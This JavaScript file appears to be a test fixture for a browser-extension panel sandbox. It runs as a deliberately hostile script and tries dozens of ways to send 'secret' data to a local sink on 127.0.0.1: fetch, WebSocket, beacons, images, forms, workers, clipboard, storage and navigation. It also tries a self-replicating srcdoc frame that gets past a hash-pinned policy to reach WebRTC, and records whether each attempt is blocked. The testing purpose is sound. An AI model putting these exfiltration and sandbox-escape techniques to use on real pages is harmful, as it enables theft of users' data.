// The control that shows why no script of an extension runs in a panel: a window that DOES run a hostile script, under the
// panel's real policy otherwise (only the script rule is opened for it) and after the panel bootstrap has removed the
// network and WebRTC constructors from the window. Every attempt goes to the sink on 127.0.0.1 (the port replaces
// __SINK_PORT__). The result of each is posted to the window that embeds the document as { event: "results", results }.
//
// outcome: "blocked" = failed; "LEAK" = it worked; "undefined" = the global is missing; "DEFINED" = it exists;
// "reachable" = a WebRTC constructor could be taken from a frame the script made (the NN-02 problem).
(async function () {
  var SRC = document.currentScript.textContent;
  var SINK = "http://127.0.0.1:__SINK_PORT__";
  var WSSINK = "ws://127.0.0.1:__SINK_PORT__";
  var results = [];
  function rec(name, outcome, detail) { results.push({ name: name, outcome: outcome, detail: String(detail === undefined ? "" : detail).slice(0, 160) }); }
  function timeout(ms) { return new Promise(function (r) { setTimeout(function () { r({ timeout: true }); }, ms); }); }
  async function attempt(name, fn) {
    try {
      var r = await Promise.race([fn(), timeout(3000)]);
      if (r && r.leak) rec(name, "LEAK", r.d);
      else rec(name, "blocked", r && r.timeout ? "no result before the timeout" : r && r.d);
    } catch (e) { rec(name, "blocked", (e && e.name) + ": " + (e && e.message)); }
  }
  function sleep(ms) { return new Promise(function (r) { setTimeout(r, ms); }); }
  function load(el, ms) {
    return new Promise(function (res) {
      el.onload = function () { res({ leak: true, d: "loaded" }); };
      el.onerror = function () { res({ d: "error event" }); };
      document.body.appendChild(el);
      setTimeout(function () { res({ d: "no load before the timeout" }); }, ms || 1500);
    });
  }

  // What the bootstrap did to this window.
  ["RTCPeerConnection", "webkitRTCPeerConnection", "RTCSessionDescription", "RTCIceCandidate", "fetch", "XMLHttpRequest", "WebSocket", "EventSource", "WebTransport", "Worker", "SharedWorker"].forEach(function (n) {
    rec("window typeof " + n, typeof window[n] === "undefined" ? "undefined" : "DEFINED", typeof window[n]);
  });

  // Network, from the window itself.
  await attempt("fetch", async function () { var r = await window.__fetch(SINK + "/t/fetch?d=secret"); return { leak: true, d: "status " + r.status }; });
  await attempt("XMLHttpRequest", function () { return new Promise(function (res) { var x = new window.__XHR(); x.open("GET", SINK + "/t/xhr"); x.onload = function () { res({ leak: true, d: "status " + x.status }); }; x.onerror = function () { res({ d: "error event" }); }; x.send(); }); });
  await attempt("WebSocket", function () { return new Promise(function (res) { var w = new window.__WS(WSSINK + "/t/ws"); w.onopen = function () { res({ leak: true, d: "open" }); }; w.onerror = function () { res({ d: "error event" }); }; w.onclose = function () { res({ d: "closed" }); }; }); });
  await attempt("EventSource", function () { return new Promise(function (res) { var e = new window.__ES(SINK + "/t/es"); e.onopen = function () { res({ leak: true, d: "open" }); }; e.onerror = function () { res({ d: "error event" }); }; }); });
  await attempt("WebTransport", async function () { if (!window.__WT) return { d: "n/a" }; var w = new window.__WT("https://127.0.0.1:__SINK_PORT__/t/wt"); await w.ready; return { leak: true, d: "ready" }; });
  await attempt("sendBeacon", async function () { var ok = window.__beacon.call(navigator, SINK + "/t/beacon", "secret"); await sleep(400); return { d: "queued: " + ok + " (the sink's log says whether it arrived)" }; });
  // Loads that need no API.
  await attempt("img", function () { var i = new Image(); i.src = SINK + "/t/img"; return load(i); });
  await attempt("css link", function () { var l = document.createElement("link"); l.rel = "stylesheet"; l.href = SINK + "/t/css"; return load(l); });
  await attempt("font", async function () { var f = new FontFace("x", "url(" + SINK + "/t/font)"); await f.load(); return { leak: true, d: "loaded" }; });
  await attempt("prefetch/preload link", function () { var l = document.createElement("link"); l.rel = "preload"; l.as = "fetch"; l.crossOrigin = ""; l.href = SINK + "/t/preload"; var p = document.createElement("link"); p.rel = "prefetch"; p.href = SINK + "/t/prefetch"; document.head.appendChild(p); return load(l); });
  await attempt("script element", function () { var s = document.createElement("script"); s.src = SINK + "/t/script.js"; return load(s); });
  await attempt("form submit", function () { var f = document.createElement("form"); f.action = SINK + "/t/form"; f.method = "post"; var i = document.createElement("input"); i.name = "d"; i.value = "secret"; f.appendChild(i); document.body.appendChild(f); f.submit(); return sleep(500).then(function () { return { d: "submitted; the sink's log says whether it arrived" }; }); });
  await attempt("import()", function () { return import(SINK + "/t/import.js").then(function () { return { leak: true, d: "imported" }; }); });
  await attempt("eval / new Function", function () { try { (0, eval)("1"); return { leak: true, d: "eval ran" }; } catch (e) { try { new Function("return 1")(); return { leak: true, d: "Function ran" }; } catch (e2) { return { d: e2.name }; } } });
  // Workers.
  await attempt("Worker (blob)", function () { var w = new window.__Worker(URL.createObjectURL(new Blob(["postMessage(1)"], { type: "text/javascript" }))); return new Promise(function (res) { w.onmessage = function () { res({ leak: true, d: "ran" }); }; w.onerror = function () { res({ d: "error event" }); }; }); });
  await attempt("SharedWorker", function () { var w = new window.__SW(SINK + "/t/shared.js"); return new Promise(function (res) { w.port.onmessage = function () { res({ leak: true, d: "ran" }); }; w.onerror = function () { res({ d: "error event" }); }; }); });
  await attempt("serviceWorker.register", function () { return navigator.serviceWorker.register(SINK + "/t/sw.js").then(function () { return { leak: true, d: "registered" }; }); });
  // The window, storage, clipboard.
  await attempt("window.open", function () { var w = window.open(SINK + "/t/open"); return sleep(500).then(function () { return w ? { leak: true, d: "opened" } : { d: "null" }; }); });
  await attempt("top.location", function () { top.location = SINK + "/t/top"; return { d: "no error" }; });
  await attempt("parent.document", function () { return { leak: !!parent.document.body, d: "read" }; });
  await attempt("document.domain", function () { document.domain = "127.0.0.1"; return { leak: true, d: "set" }; });
  await attempt("localStorage", function () { localStorage.setItem("a", "b"); return { leak: true, d: "set" }; });
  await attempt("sessionStorage", function () { sessionStorage.setItem("a", "b"); return { leak: true, d: "set" }; });
  await attempt("indexedDB", function () { return new Promise(function (res) { var r = indexedDB.open("x"); r.onsuccess = function () { res({ leak: true, d: "opened" }); }; r.onerror = function () { res({ d: "error event" }); }; }); });
  await attempt("document.cookie", function () { document.cookie = "a=b"; return document.cookie ? { leak: true, d: "set" } : { d: "empty" }; });
  await attempt("clipboard.writeText", function () { return navigator.clipboard.writeText("secret").then(function () { return { leak: true, d: "written" }; }); });
  await attempt("clipboard.readText", function () { return navigator.clipboard.readText().then(function () { return { leak: true, d: "read" }; }); });
  await attempt("BroadcastChannel", function () { new BroadcastChannel("nn-bc").postMessage("secret"); return { d: "posted (the test checks that the app window received nothing)" }; });

  // WebRTC, the way NN-02 describes: the constructors are gone from this window, but a frame made by the script is a new
  // realm that has them. The frame is cross-origin (a sandboxed frame inside a sandboxed document gets an origin of its
  // own), so the script cannot reach into it; it needs script of its own in the frame. `frame-src` does not apply to an
  // about:blank or srcdoc frame, and the frame inherits this document's policy, so the question is whether the policy
  // lets a script run there. With the script pinned by hash, the script can put ITSELF there (a quine: the same text has
  // the same hash), pass its secret on with postMessage, and take it out through WebRTC.
  function viaFrame(label, make) {
    return new Promise(function (res) {
      var done = false;
      function finish(outcome, detail) { if (done) return; done = true; window.removeEventListener("message", onmsg); rec("WebRTC via " + label, outcome, detail); res(); }
      function onmsg(e) { if (e.data && e.data.childResult) finish(e.data.childResult.result === "reachable" ? "reachable" : "blocked", JSON.stringify(e.data.childResult)); }
      window.addEventListener("message", onmsg);
      try { var f = document.createElement("iframe"); f.name = "nn-child"; make(f); document.body.appendChild(f); } catch (e) { finish("blocked", e.name + ": " + e.message); }
      setTimeout(function () { finish("blocked", "no script ran in the frame"); }, 3500);
    });
  }
  var CHILD_PAGE = "<script>parent.postMessage({ childResult: { result: 'ran' } }, '*')<\/script>";
  await viaFrame("a srcdoc frame that runs this script again (same text, same hash)", function (f) { f.srcdoc = "<script>" + SRC + "<\/script>"; });
  await viaFrame("a srcdoc frame with a script of its own", function (f) { f.srcdoc = CHILD_PAGE; });
  await viaFrame("a javascript: frame", function (f) { f.src = "javascript:parent.postMessage({ childResult: { result: 'ran' } }, '*')"; });
  await viaFrame("a data: frame", function (f) { f.src = "data:text/html," + encodeURIComponent(CHILD_PAGE); });
  await viaFrame("a blob: frame", function (f) { f.src = URL.createObjectURL(new Blob([CHILD_PAGE], { type: "text/html" })); });
  await viaFrame("an empty iframe made by innerHTML with onload", function (f) { f.setAttribute("onload", "parent.postMessage({ childResult: { result: 'ran' } }, '*')"); f.srcdoc = "<p>x</p>"; });
  // Reading into a frame is refused: it is cross-origin.
  try { var probe = document.createElement("iframe"); document.body.appendChild(probe); rec("reading the constructor out of an empty iframe", probe.contentWindow.RTCPeerConnection ? "reachable" : "blocked", "readable"); } catch (e) { rec("reading the constructor out of an empty iframe", "blocked", e.name); }

  parent.postMessage({ event: "results", results: results }, "*");
  // Last, because it replaces this document: a navigation of the frame itself, which no policy of the engines refuses.
  await sleep(300);
  location.href = SINK + "/t/navigate";
})();
